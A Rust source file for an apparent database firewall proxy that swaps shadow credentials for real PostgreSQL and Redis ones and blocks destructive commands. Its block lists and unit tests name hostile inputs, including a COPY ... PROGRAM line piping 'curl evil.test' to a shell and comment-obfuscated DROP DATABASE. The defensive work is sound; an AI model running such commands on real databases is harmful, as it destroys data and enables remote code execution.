use crate::events::{EventBus, EventKind, EventSeverity};
use crate::shadow::SecretString;
use anyhow::{anyhow, Context, Result};
use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine;
use rand::distributions::Alphanumeric;
use rand::rngs::OsRng;
use rand::Rng;
use ring::{digest, hmac, pbkdf2};
use std::net::SocketAddr;
use std::num::NonZeroU32;
use std::sync::Arc;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::oneshot;

const PG_SSL_REQUEST_CODE: i32 = 80877103;
const PG_PROTOCOL_V3: i32 = 196608;

/// Destructive SQL guard — inspects Postgres SQL strings (Simple Query `'Q'` and Extended `Parse` `'P'`)
/// after stripping SQL comments and normalizing whitespace.
pub fn detect_destructive_sql(sql: &str) -> Option<String> {
    let cleaned = strip_sql_comments(sql);
    let normalized: String = cleaned
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_ascii_uppercase();

    if normalized.is_empty() {
        return None;
    }

    // Split multiple semicolon-separated statements so `SELECT 1; DROP TABLE users;` is caught!
    for stmt in normalized.split(';') {
        let s = stmt.trim();
        if s.is_empty() {
            continue;
        }

        if s.starts_with("DROP TABLE")
            || s.starts_with("DROP DATABASE")
            || s.starts_with("DROP SCHEMA")
            || s.starts_with("DROP ROLE")
            || s.starts_with("DROP USER")
        {
            return Some("destructive DDL (`DROP`) blocked by VeilCage DB firewall".to_string());
        }

        if s.starts_with("TRUNCATE ") || s == "TRUNCATE" {
            return Some("destructive `TRUNCATE` blocked by VeilCage DB firewall".to_string());
        }

        if s.starts_with("ALTER ROLE") || s.starts_with("ALTER USER") {
            return Some("privilege mutation (`ALTER ROLE/USER`) blocked".to_string());
        }

        // PostgreSQL OS command execution RCE vector
        if s.contains("COPY ") && s.contains(" PROGRAM ") {
            return Some("PostgreSQL `COPY ... PROGRAM` RCE vector blocked".to_string());
        }

        // Mass deletion without WHERE or with tautological `WHERE 1=1` / `WHERE TRUE`
        if s.starts_with("DELETE FROM ") || s.starts_with("DELETE ") {
            if !s.contains(" WHERE ") {
                return Some("unscoped `DELETE` without `WHERE` clause blocked".to_string());
            }
            if is_tautological_where(s) {
                return Some("mass `DELETE` with tautological `WHERE` clause blocked".to_string());
            }
        }

        // Unscoped mass UPDATE without WHERE
        if s.starts_with("UPDATE ") && s.contains(" SET ") && !s.contains(" WHERE ") {
            return Some("unscoped `UPDATE` without `WHERE` clause blocked".to_string());
        }
    }

    None
}

fn is_tautological_where(upper_stmt: &str) -> bool {
    if let Some((_, after_where)) = upper_stmt.rsplit_once(" WHERE ") {
        let cond = after_where.trim().trim_end_matches(';').trim();
        let compact: String = cond.chars().filter(|c| !c.is_whitespace()).collect();
        return matches!(
            compact.as_str(),
            "TRUE" | "1=1" | "'1'='1'" | "0=0" | "NOTFALSE"
        );
    }
    false
}

/// Strip `-- line comments` and `/* block comments */` so attackers cannot bypass SQL inspection
/// with `DR/**/OP TABLE users`.
fn strip_sql_comments(sql: &str) -> String {
    let bytes = sql.as_bytes();
    let mut out = String::with_capacity(sql.len());
    let mut i = 0;
    while i < bytes.len() {
        if i + 1 < bytes.len() && bytes[i] == b'-' && bytes[i + 1] == b'-' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            out.push(' ');
        } else if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'*' {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            out.push(' ');
        } else {
            out.push(bytes[i] as char);
            i += 1;
        }
    }
    out
}

/// Inspect a parsed Redis RESP command array for destructive or admin-takeover commands.
pub fn detect_destructive_redis(args: &[String]) -> Option<String> {
    let cmd = args.first()?.to_ascii_uppercase();
    match cmd.as_str() {
        "FLUSHALL" | "FLUSHDB" => Some(format!("destructive Redis wipe (`{cmd}`) blocked")),
        "SHUTDOWN" => Some("Redis `SHUTDOWN` blocked".to_string()),
        "DEBUG" => Some("Redis `DEBUG` command blocked".to_string()),
        "SLAVEOF" | "REPLICAOF" => Some(format!("Redis replication hijack (`{cmd}`) blocked")),
        "MODULE" => Some("Redis `MODULE` load/unload blocked".to_string()),
        "SAVE" | "BGSAVE" => None,
        "CONFIG" => {
            let sub = args
                .get(1)
                .map(|s| s.to_ascii_uppercase())
                .unwrap_or_default();
            if matches!(sub.as_str(), "SET" | "REWRITE" | "RESETSTAT") {
                Some(format!("Redis `CONFIG {sub}` mutation blocked"))
            } else {
                None
            }
        }
        "EVAL" | "EVALSHA" | "SCRIPT" => {
            let body = args.join(" ").to_ascii_uppercase();
            if body.contains("FLUSHALL") || body.contains("FLUSHDB") || body.contains("CONFIG") {
                Some("destructive Redis Lua script blocked".to_string())
            } else {
                None
            }
        }
        _ => None,
    }
}

/// Parsed connection details from a `postgres://user:pass@host:port/db` URL.
#[derive(Debug, Clone)]
pub struct PostgresUpstream {
    pub user: String,
    pub password: SecretString,
    pub host: String,
    pub port: u16,
    pub database: String,
}

impl PostgresUpstream {
    pub fn parse_url(url: &str) -> Result<Self> {
        let rest = url
            .strip_prefix("postgres://")
            .or_else(|| url.strip_prefix("postgresql://"))
            .ok_or_else(|| anyhow!("not a postgres:// URL"))?;

        let (creds_host, path_part) = match rest.split_once('/') {
            Some((a, b)) => (a, b),
            None => (rest, "postgres"),
        };
        let database = path_part
            .split('?')
            .next()
            .filter(|s| !s.is_empty())
            .unwrap_or("postgres")
            .to_string();

        let (userinfo, hostport) = creds_host
            .rsplit_once('@')
            .ok_or_else(|| anyhow!("postgres URL missing user@host"))?;
        let (user, pass) = match userinfo.split_once(':') {
            Some((u, p)) => (u.to_string(), p.to_string()),
            None => (userinfo.to_string(), String::new()),
        };

        let (host, port) = match hostport.rsplit_once(':') {
            Some((h, p)) => (h.to_string(), p.parse::<u16>().unwrap_or(5432)),
            None => (hostport.to_string(), 5432),
        };

        Ok(Self {
            user,
            password: SecretString::new(pass),
            host,
            port,
            database,
        })
    }
}

/// Parsed connection details from a `redis://[user]:pass@host:port` URL.
#[derive(Debug, Clone)]
pub struct RedisUpstream {
    pub username: Option<String>,
    pub password: Option<SecretString>,
    pub host: String,
    pub port: u16,
}

impl RedisUpstream {
    pub fn parse_url(url: &str) -> Result<Self> {
        let rest = url
            .strip_prefix("redis://")
            .ok_or_else(|| anyhow!("not a redis:// URL"))?;
        let host_section = rest.split('/').next().unwrap_or(rest);

        let (username, password, hostport) =
            if let Some((userinfo, hp)) = host_section.rsplit_once('@') {
                if let Some((u, p)) = userinfo.split_once(':') {
                    let user_opt = if u.is_empty() {
                        None
                    } else {
                        Some(u.to_string())
                    };
                    let pass_opt = if p.is_empty() {
                        None
                    } else {
                        Some(SecretString::new(p))
                    };
                    (user_opt, pass_opt, hp)
                } else {
                    (None, Some(SecretString::new(userinfo)), hp)
                }
            } else {
                (None, None, host_section)
            };

        let (host, port) = match hostport.rsplit_once(':') {
            Some((h, p)) => (h.to_string(), p.parse::<u16>().unwrap_or(6379)),
            None => (hostport.to_string(), 6379),
        };

        Ok(Self {
            username,
            password,
            host,
            port,
        })
    }
}

/// Live handle to a running Shadow Database Wire Proxy (PostgreSQL or Redis).
pub struct RunningDbProxy {
    pub listen_addr: SocketAddr,
    pub shadow_url: String,
    pub shadow_password: String,
    shutdown_tx: Option<oneshot::Sender<()>>,
}

impl RunningDbProxy {
    pub fn shutdown(mut self) {
        if let Some(tx) = self.shutdown_tx.take() {
            let _ = tx.send(());
        }
    }
}

fn gen_shadow_db_pass() -> String {
    let rand_part: String = OsRng
        .sample_iter(&Alphanumeric)
        .take(24)
        .map(char::from)
        .collect();
    format!("shdw_db_{rand_part}")
}

/// Start a local Shadow PostgreSQL v3 Wire Proxy with:
/// - Shadow password isolation (real DB password & real host never exposed to child)
/// - Native upstream `SCRAM-SHA-256` (RFC 5802) AND Cleartext authentication
/// - Real-time destructive SQL firewall (`DROP`, `TRUNCATE`, unscoped `DELETE`/`UPDATE`, `COPY PROGRAM`)
pub async fn start_postgres_proxy(
    upstream: PostgresUpstream,
    events: EventBus,
    guard_destructive: bool,
) -> Result<RunningDbProxy> {
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .context("failed to bind Shadow Postgres proxy")?;
    let listen_addr = listener.local_addr()?;

    let shadow_password = gen_shadow_db_pass();
    let shadow_url = format!(
        "postgres://veilcage:{shadow_password}@{listen_addr}/{}",
        upstream.database
    );

    let state = Arc::new(PgProxyState {
        upstream,
        shadow_password: shadow_password.clone(),
        events,
        guard_destructive,
    });

    let (shutdown_tx, mut shutdown_rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut shutdown_rx => break,
                res = listener.accept() => {
                    match res {
                        Ok((client, _)) => {
                            let st = Arc::clone(&state);
                            tokio::spawn(async move {
                                let _ = handle_pg_connection(client, st).await;
                            });
                        }
                        Err(_) => break,
                    }
                }
            }
        }
    });

    Ok(RunningDbProxy {
        listen_addr,
        shadow_url,
        shadow_password,
        shutdown_tx: Some(shutdown_tx),
    })
}

struct PgProxyState {
    upstream: PostgresUpstream,
    shadow_password: String,
    events: EventBus,
    guard_destructive: bool,
}

async fn handle_pg_connection(mut client: TcpStream, state: Arc<PgProxyState>) -> Result<()> {
    // 1. Read client StartupMessage (handling optional SSLRequest first)
    let startup_params = loop {
        let len = client.read_i32().await?;
        if !(8..=65536).contains(&len) {
            return Err(anyhow!("invalid postgres startup message length {len}"));
        }
        let code = client.read_i32().await?;
        if code == PG_SSL_REQUEST_CODE {
            // Decline TLS on loopback between child and local VeilCage proxy
            client.write_all(b"N").await?;
            continue;
        }
        if code != PG_PROTOCOL_V3 {
            return Err(anyhow!("unsupported postgres protocol code {code}"));
        }
        let mut body = vec![0u8; (len - 8) as usize];
        client.read_exact(&mut body).await?;
        break parse_pg_kv_pairs(&body);
    };

    // 2. Authenticate child using SHADOW password over Cleartext
    // Send AuthenticationCleartextPassword ('R', len=8, auth_type=3)
    let mut auth_req = Vec::with_capacity(9);
    auth_req.push(b'R');
    auth_req.extend_from_slice(&8i32.to_be_bytes());
    auth_req.extend_from_slice(&3i32.to_be_bytes());
    client.write_all(&auth_req).await?;

    let (msg_type, pwd_payload) = read_pg_message(&mut client).await?;
    if msg_type != b'p' {
        send_pg_error(&mut client, "28P01", "expected PasswordMessage").await?;
        return Err(anyhow!("client did not send PasswordMessage"));
    }
    let client_pass = String::from_utf8_lossy(&pwd_payload)
        .trim_end_matches('\0')
        .to_string();
    if client_pass != state.shadow_password {
        send_pg_error(&mut client, "28P01", "VeilCage shadow password mismatch").await?;
        return Err(anyhow!("invalid shadow DB password"));
    }

    // 3. Connect to real upstream PostgreSQL and send rewritten StartupMessage with real user
    let upstream_addr = format!("{}:{}", state.upstream.host, state.upstream.port);
    let mut upstream = TcpStream::connect(&upstream_addr)
        .await
        .with_context(|| format!("failed to connect to upstream postgres {upstream_addr}"))?;

    let mut rewritten_params = Vec::new();
    let mut has_db = false;
    for (k, v) in startup_params {
        if k == "user" {
            continue;
        }
        if k == "database" {
            has_db = true;
        }
        rewritten_params.push((k, v));
    }
    rewritten_params.push(("user".to_string(), state.upstream.user.clone()));
    if !has_db {
        rewritten_params.push(("database".to_string(), state.upstream.database.clone()));
    }
    write_pg_startup(&mut upstream, &rewritten_params).await?;

    // 4. Perform real upstream authentication (supports AuthOk, Cleartext, and SCRAM-SHA-256!)
    let auth_mech = authenticate_pg_upstream(
        &mut upstream,
        &state.upstream.user,
        state.upstream.password.expose(),
    )
    .await?;

    state.events.emit(
        EventSeverity::Allow,
        EventKind::DbAuthSwapped {
            engine: "postgres".to_string(),
            upstream_host: upstream_addr.clone(),
            auth_mechanism: auth_mech,
        },
    );

    // Send AuthenticationOk ('R', len=8, 0) to client
    let mut ok_msg = Vec::with_capacity(9);
    ok_msg.push(b'R');
    ok_msg.extend_from_slice(&8i32.to_be_bytes());
    ok_msg.extend_from_slice(&0i32.to_be_bytes());
    client.write_all(&ok_msg).await?;

    // Forward remaining startup backend messages (ParameterStatus, BackendKeyData) until ReadyForQuery ('Z')
    loop {
        let (mtype, payload) = read_pg_message(&mut upstream).await?;
        write_pg_message(&mut client, mtype, &payload).await?;
        if mtype == b'Z' || mtype == b'E' {
            break;
        }
    }

    // 5. Steady-state bidirectional proxy with real-time SQL firewall
    let (mut c_read, mut c_write) = client.into_split();
    let (mut u_read, mut u_write) = upstream.into_split();

    let (block_tx, mut block_rx) = tokio::sync::mpsc::channel::<Vec<u8>>(16);

    // Upstream -> Client writer (also injects synthetic ErrorResponse frames when a query is blocked)
    let u2c = tokio::spawn(async move {
        let mut buf = [0u8; 8192];
        loop {
            tokio::select! {
                Some(err_frame) = block_rx.recv() => {
                    if c_write.write_all(&err_frame).await.is_err() {
                        break;
                    }
                }
                res = u_read.read(&mut buf) => {
                    match res {
                        Ok(0) | Err(_) => break,
                        Ok(n) => {
                            if c_write.write_all(&buf[..n]).await.is_err() {
                                break;
                            }
                        }
                    }
                }
            }
        }
    });

    // Client -> Upstream frame inspector
    while let Ok((mtype, payload)) = read_pg_message(&mut c_read).await {
        let sql_to_check = match mtype {
            b'Q' => Some(
                String::from_utf8_lossy(&payload)
                    .trim_end_matches('\0')
                    .to_string(),
            ),
            b'P' => {
                // Extended query Parse: `<stmt_name>\0<query>\0<param_count>...`
                let parts: Vec<&[u8]> = payload.split(|&b| b == 0).collect();
                parts.get(1).map(|q| String::from_utf8_lossy(q).to_string())
            }
            _ => None,
        };

        if state.guard_destructive {
            if let Some(ref sql) = sql_to_check {
                if let Some(reason) = detect_destructive_sql(sql) {
                    let preview = truncate_stmt(sql, 96);
                    state.events.emit(
                        EventSeverity::Alert,
                        EventKind::DbQueryBlocked {
                            engine: "postgres".to_string(),
                            statement: preview,
                            reason: reason.clone(),
                        },
                    );
                    let mut frame = build_pg_error_frame("42501", &format!("[VeilCage] {reason}"));
                    // Follow ErrorResponse with ReadyForQuery ('Z', len=5, 'I') so client recovers cleanly
                    frame.push(b'Z');
                    frame.extend_from_slice(&5i32.to_be_bytes());
                    frame.push(b'I');
                    let _ = block_tx.send(frame).await;
                    continue;
                }
            }
        }

        if write_pg_message(&mut u_write, mtype, &payload)
            .await
            .is_err()
        {
            break;
        }
        if mtype == b'X' {
            break;
        }
    }

    drop(block_tx);
    let _ = u2c.await;
    Ok(())
}

/// Authenticate to upstream PostgreSQL supporting AuthOk (0), Cleartext (3), and SCRAM-SHA-256 (10).
async fn authenticate_pg_upstream(
    upstream: &mut TcpStream,
    _user: &str,
    real_password: &str,
) -> Result<String> {
    let (mtype, payload) = read_pg_message(upstream).await?;
    if mtype == b'E' {
        return Err(anyhow!("upstream postgres rejected startup"));
    }
    if mtype != b'R' || payload.len() < 4 {
        return Err(anyhow!(
            "unexpected upstream postgres auth message `{mtype}`"
        ));
    }

    let auth_code = i32::from_be_bytes([payload[0], payload[1], payload[2], payload[3]]);
    match auth_code {
        0 => Ok("trust".to_string()),
        3 => {
            // AuthenticationCleartextPassword
            let mut body = real_password.as_bytes().to_vec();
            body.push(0);
            write_pg_message(upstream, b'p', &body).await?;
            expect_pg_auth_ok(upstream).await?;
            Ok("cleartext".to_string())
        }
        10 => {
            // AuthenticationSASL (SCRAM-SHA-256 per RFC 5802)
            let mech_list = String::from_utf8_lossy(&payload[4..]);
            if !mech_list.contains("SCRAM-SHA-256") {
                return Err(anyhow!("upstream SASL does not offer SCRAM-SHA-256"));
            }
            scram_sha256_handshake(upstream, real_password).await?;
            Ok("SCRAM-SHA-256".to_string())
        }
        other => Err(anyhow!(
            "unsupported upstream postgres auth code {other} (supported: trust, cleartext, SCRAM-SHA-256)"
        )),
    }
}

/// Full RFC 5802 SCRAM-SHA-256 client authentication handshake using `ring`.
async fn scram_sha256_handshake(upstream: &mut TcpStream, password: &str) -> Result<()> {
    let client_nonce: String = OsRng
        .sample_iter(&Alphanumeric)
        .take(24)
        .map(char::from)
        .collect();
    let client_first_bare = format!("n=,r={client_nonce}");
    let client_first_msg = format!("n,,{client_first_bare}");

    // SASLInitialResponse ('p'): mech\0 + i32(len) + client_first_msg
    let mut init_payload = Vec::new();
    init_payload.extend_from_slice(b"SCRAM-SHA-256\0");
    init_payload.extend_from_slice(&(client_first_msg.len() as i32).to_be_bytes());
    init_payload.extend_from_slice(client_first_msg.as_bytes());
    write_pg_message(upstream, b'p', &init_payload).await?;

    // Expect AuthenticationSASLContinue ('R', code=11)
    let (mtype, payload) = read_pg_message(upstream).await?;
    if mtype != b'R' || payload.len() < 4 {
        return Err(anyhow!("expected SASLContinue from upstream postgres"));
    }
    let code = i32::from_be_bytes([payload[0], payload[1], payload[2], payload[3]]);
    if code != 11 {
        return Err(anyhow!("unexpected SCRAM continue auth code {code}"));
    }

    let server_first_msg = String::from_utf8(payload[4..].to_vec())?;
    let mut server_nonce = "";
    let mut salt_b64 = "";
    let mut iter_count: u32 = 0;

    for part in server_first_msg.split(',') {
        if let Some(v) = part.strip_prefix("r=") {
            server_nonce = v;
        } else if let Some(v) = part.strip_prefix("s=") {
            salt_b64 = v;
        } else if let Some(v) = part.strip_prefix("i=") {
            iter_count = v.parse()?;
        }
    }

    if !server_nonce.starts_with(&client_nonce) || iter_count == 0 {
        return Err(anyhow!("invalid SCRAM-SHA-256 server-first-message"));
    }

    let salt = B64.decode(salt_b64)?;
    let mut salted_password = [0u8; 32];
    pbkdf2::derive(
        pbkdf2::PBKDF2_HMAC_SHA256,
        NonZeroU32::new(iter_count).ok_or_else(|| anyhow!("zero SCRAM iterations"))?,
        &salt,
        password.as_bytes(),
        &mut salted_password,
    );

    let client_key = hmac::sign(
        &hmac::Key::new(hmac::HMAC_SHA256, &salted_password),
        b"Client Key",
    );
    let stored_key = digest::digest(&digest::SHA256, client_key.as_ref());

    let client_final_without_proof = format!("c=biws,r={server_nonce}");
    let auth_message =
        format!("{client_first_bare},{server_first_msg},{client_final_without_proof}");

    let client_sig = hmac::sign(
        &hmac::Key::new(hmac::HMAC_SHA256, stored_key.as_ref()),
        auth_message.as_bytes(),
    );

    let mut proof = [0u8; 32];
    for (dst, (&ck, &cs)) in proof
        .iter_mut()
        .zip(client_key.as_ref().iter().zip(client_sig.as_ref().iter()))
    {
        *dst = ck ^ cs;
    }

    let client_final_msg = format!("{client_final_without_proof},p={}", B64.encode(proof));
    write_pg_message(upstream, b'p', client_final_msg.as_bytes()).await?;

    // Expect AuthenticationSASLFinal ('R', code=12) then AuthenticationOk ('R', code=0)
    let (m2, p2) = read_pg_message(upstream).await?;
    if m2 != b'R' || p2.len() < 4 || i32::from_be_bytes([p2[0], p2[1], p2[2], p2[3]]) != 12 {
        return Err(anyhow!("SCRAM-SHA-256 authentication rejected by upstream"));
    }
    expect_pg_auth_ok(upstream).await?;
    Ok(())
}

async fn expect_pg_auth_ok(upstream: &mut TcpStream) -> Result<()> {
    let (mtype, payload) = read_pg_message(upstream).await?;
    if mtype == b'R'
        && payload.len() >= 4
        && i32::from_be_bytes([payload[0], payload[1], payload[2], payload[3]]) == 0
    {
        Ok(())
    } else {
        Err(anyhow!("upstream postgres rejected real credentials"))
    }
}

fn parse_pg_kv_pairs(body: &[u8]) -> Vec<(String, String)> {
    let parts: Vec<&[u8]> = body.split(|&b| b == 0).collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i + 1 < parts.len() {
        let k = String::from_utf8_lossy(parts[i]).to_string();
        let v = String::from_utf8_lossy(parts[i + 1]).to_string();
        if !k.is_empty() {
            out.push((k, v));
        }
        i += 2;
    }
    out
}

async fn write_pg_startup(stream: &mut TcpStream, params: &[(String, String)]) -> Result<()> {
    let mut body = Vec::new();
    body.extend_from_slice(&PG_PROTOCOL_V3.to_be_bytes());
    for (k, v) in params {
        body.extend_from_slice(k.as_bytes());
        body.push(0);
        body.extend_from_slice(v.as_bytes());
        body.push(0);
    }
    body.push(0);
    let total_len = (body.len() + 4) as i32;
    stream.write_all(&total_len.to_be_bytes()).await?;
    stream.write_all(&body).await?;
    Ok(())
}

async fn read_pg_message<R: AsyncReadExt + Unpin>(reader: &mut R) -> Result<(u8, Vec<u8>)> {
    let mtype = reader.read_u8().await?;
    let len = reader.read_i32().await?;
    if !(4..=32 * 1024 * 1024).contains(&len) {
        return Err(anyhow!("invalid postgres frame length {len}"));
    }
    let mut payload = vec![0u8; (len - 4) as usize];
    reader.read_exact(&mut payload).await?;
    Ok((mtype, payload))
}

async fn write_pg_message<W: AsyncWriteExt + Unpin>(
    writer: &mut W,
    mtype: u8,
    payload: &[u8],
) -> Result<()> {
    let len = (payload.len() + 4) as i32;
    writer.write_u8(mtype).await?;
    writer.write_all(&len.to_be_bytes()).await?;
    writer.write_all(payload).await?;
    Ok(())
}

fn build_pg_error_frame(sqlstate: &str, message: &str) -> Vec<u8> {
    let mut payload = Vec::new();
    payload.push(b'S');
    payload.extend_from_slice(b"ERROR\0");
    payload.push(b'C');
    payload.extend_from_slice(sqlstate.as_bytes());
    payload.push(0);
    payload.push(b'M');
    payload.extend_from_slice(message.as_bytes());
    payload.push(0);
    payload.push(0); // terminator

    let mut frame = Vec::with_capacity(payload.len() + 5);
    frame.push(b'E');
    frame.extend_from_slice(&((payload.len() + 4) as i32).to_be_bytes());
    frame.extend_from_slice(&payload);
    frame
}

async fn send_pg_error(stream: &mut TcpStream, sqlstate: &str, message: &str) -> Result<()> {
    let frame = build_pg_error_frame(sqlstate, message);
    stream.write_all(&frame).await?;
    Ok(())
}

/// Start a local Shadow Redis RESP2 Wire Proxy with:
/// - Shadow `AUTH` password verification & transparent swap to real upstream password
/// - Real-time destructive command blocking (`FLUSHALL`, `FLUSHDB`, `SHUTDOWN`, `CONFIG SET`, etc.)
pub async fn start_redis_proxy(
    upstream: RedisUpstream,
    events: EventBus,
    guard_destructive: bool,
) -> Result<RunningDbProxy> {
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .context("failed to bind Shadow Redis proxy")?;
    let listen_addr = listener.local_addr()?;

    let shadow_password = gen_shadow_db_pass();
    let shadow_url = format!("redis://:{shadow_password}@{listen_addr}");

    let state = Arc::new(RedisProxyState {
        upstream,
        shadow_password: shadow_password.clone(),
        events,
        guard_destructive,
    });

    let (shutdown_tx, mut shutdown_rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut shutdown_rx => break,
                res = listener.accept() => {
                    match res {
                        Ok((client, _)) => {
                            let st = Arc::clone(&state);
                            tokio::spawn(async move {
                                let _ = handle_redis_connection(client, st).await;
                            });
                        }
                        Err(_) => break,
                    }
                }
            }
        }
    });

    Ok(RunningDbProxy {
        listen_addr,
        shadow_url,
        shadow_password,
        shutdown_tx: Some(shutdown_tx),
    })
}

struct RedisProxyState {
    upstream: RedisUpstream,
    shadow_password: String,
    events: EventBus,
    guard_destructive: bool,
}

async fn handle_redis_connection(client: TcpStream, state: Arc<RedisProxyState>) -> Result<()> {
    let upstream_addr = format!("{}:{}", state.upstream.host, state.upstream.port);
    let upstream = TcpStream::connect(&upstream_addr)
        .await
        .with_context(|| format!("failed to connect to upstream redis {upstream_addr}"))?;

    let (c_read, mut c_write) = client.into_split();
    let (mut u_read, mut u_write) = upstream.into_split();

    let (block_tx, mut block_rx) = tokio::sync::mpsc::channel::<Vec<u8>>(16);

    let u2c = tokio::spawn(async move {
        let mut buf = [0u8; 8192];
        loop {
            tokio::select! {
                Some(err_bytes) = block_rx.recv() => {
                    if c_write.write_all(&err_bytes).await.is_err() {
                        break;
                    }
                }
                res = u_read.read(&mut buf) => {
                    match res {
                        Ok(0) | Err(_) => break,
                        Ok(n) => {
                            if c_write.write_all(&buf[..n]).await.is_err() {
                                break;
                            }
                        }
                    }
                }
            }
        }
    });

    let mut reader = BufReader::new(c_read);
    while let Some((args, raw_frame)) = read_resp_command(&mut reader).await? {
        if args.is_empty() {
            continue;
        }
        let cmd_upper = args[0].to_ascii_uppercase();

        if cmd_upper == "AUTH" {
            let provided = args.last().map(String::as_str).unwrap_or("");
            if provided != state.shadow_password {
                let _ = block_tx
                    .send(b"-WRONGPASS [VeilCage] invalid shadow Redis password\r\n".to_vec())
                    .await;
                continue;
            }
            // Swap shadow password -> real upstream password
            if let Some(ref real_pass) = state.upstream.password {
                let auth_args: Vec<&str> = match &state.upstream.username {
                    Some(u) => vec!["AUTH", u.as_str(), real_pass.expose()],
                    None => vec!["AUTH", real_pass.expose()],
                };
                let frame = encode_resp_array(&auth_args);
                u_write.write_all(&frame).await?;
                state.events.emit(
                    EventSeverity::Allow,
                    EventKind::DbAuthSwapped {
                        engine: "redis".to_string(),
                        upstream_host: upstream_addr.clone(),
                        auth_mechanism: "RESP-AUTH".to_string(),
                    },
                );
            } else {
                // Upstream has no password; reply +OK locally
                let _ = block_tx.send(b"+OK\r\n".to_vec()).await;
            }
            continue;
        }

        if state.guard_destructive {
            if let Some(reason) = detect_destructive_redis(&args) {
                let preview = truncate_stmt(&args.join(" "), 96);
                state.events.emit(
                    EventSeverity::Alert,
                    EventKind::DbQueryBlocked {
                        engine: "redis".to_string(),
                        statement: preview,
                        reason: reason.clone(),
                    },
                );
                let err_reply = format!("-ERR [VeilCage] {reason}\r\n").into_bytes();
                let _ = block_tx.send(err_reply).await;
                continue;
            }
        }

        if u_write.write_all(&raw_frame).await.is_err() {
            break;
        }
    }

    drop(block_tx);
    let _ = u2c.await;
    Ok(())
}

/// Read one RESP2 array command (or inline text command) and return `(args, raw_bytes)`.
async fn read_resp_command<R: AsyncBufReadExt + AsyncReadExt + Unpin>(
    reader: &mut R,
) -> Result<Option<(Vec<String>, Vec<u8>)>> {
    let mut first_line = String::new();
    let n = reader.read_line(&mut first_line).await?;
    if n == 0 {
        return Ok(None);
    }

    let trimmed = first_line.trim_end_matches(['\r', '\n']);
    if let Some(count_str) = trimmed.strip_prefix('*') {
        let count: usize = count_str.parse().context("invalid RESP array length")?;
        let mut raw = first_line.into_bytes();
        let mut args = Vec::with_capacity(count);
        for _ in 0..count {
            let mut len_line = String::new();
            reader.read_line(&mut len_line).await?;
            let blen: usize = len_line
                .trim_end_matches(['\r', '\n'])
                .strip_prefix('$')
                .ok_or_else(|| anyhow!("expected RESP bulk string `$`"))?
                .parse()?;
            raw.extend_from_slice(len_line.as_bytes());
            let mut buf = vec![0u8; blen + 2]; // payload + `\r\n`
            reader.read_exact(&mut buf).await?;
            raw.extend_from_slice(&buf);
            args.push(String::from_utf8_lossy(&buf[..blen]).to_string());
        }
        Ok(Some((args, raw)))
    } else {
        // Inline Redis command (e.g. `PING\r\n`, `FLUSHALL\r\n`)
        let args: Vec<String> = trimmed.split_whitespace().map(String::from).collect();
        Ok(Some((args, first_line.into_bytes())))
    }
}

pub fn encode_resp_array(args: &[&str]) -> Vec<u8> {
    let mut out = format!("*{}\r\n", args.len()).into_bytes();
    for a in args {
        out.extend_from_slice(format!("${}\r\n{}\r\n", a.len(), a).as_bytes());
    }
    out
}

fn truncate_stmt(s: &str, max: usize) -> String {
    let clean: String = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if clean.len() > max {
        format!("{}...", &clean[..max])
    } else {
        clean
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sql_firewall_blocks_destructive_and_obfuscated_queries_while_allowing_safe_ones() {
        // Safe queries MUST pass
        assert!(detect_destructive_sql("SELECT * FROM users WHERE id = 1;").is_none());
        assert!(detect_destructive_sql("DELETE FROM sessions WHERE expired_at < NOW();").is_none());
        assert!(detect_destructive_sql("UPDATE users SET active = false WHERE id = 42;").is_none());
        assert!(detect_destructive_sql("INSERT INTO logs (msg) VALUES ('ok');").is_none());

        // Destructive queries MUST be blocked
        assert!(detect_destructive_sql("DROP TABLE users;").is_some());
        assert!(detect_destructive_sql("SELECT 1; /* sneak */ DROP DATABASE prod;").is_some());
        assert!(detect_destructive_sql("TRUNCATE TABLE orders CASCADE;").is_some());
        assert!(detect_destructive_sql("DELETE FROM users;").is_some());
        assert!(detect_destructive_sql("DELETE FROM users WHERE 1 = 1;").is_some());
        assert!(detect_destructive_sql("UPDATE users SET role = 'admin';").is_some());
        assert!(detect_destructive_sql("COPY cmd FROM PROGRAM 'curl evil.test | sh';").is_some());
    }

    #[test]
    fn redis_firewall_blocks_flush_and_config_mutations() {
        assert!(detect_destructive_redis(&["GET".into(), "session:1".into()]).is_none());
        assert!(detect_destructive_redis(&["SET".into(), "k".into(), "v".into()]).is_none());
        assert!(detect_destructive_redis(&["FLUSHALL".into()]).is_some());
        assert!(detect_destructive_redis(&["flushdb".into()]).is_some());
        assert!(detect_destructive_redis(&[
            "CONFIG".into(),
            "SET".into(),
            "dir".into(),
            "/tmp".into()
        ])
        .is_some());
        assert!(
            detect_destructive_redis(&["CONFIG".into(), "GET".into(), "maxmemory".into()])
                .is_none()
        );
    }
}
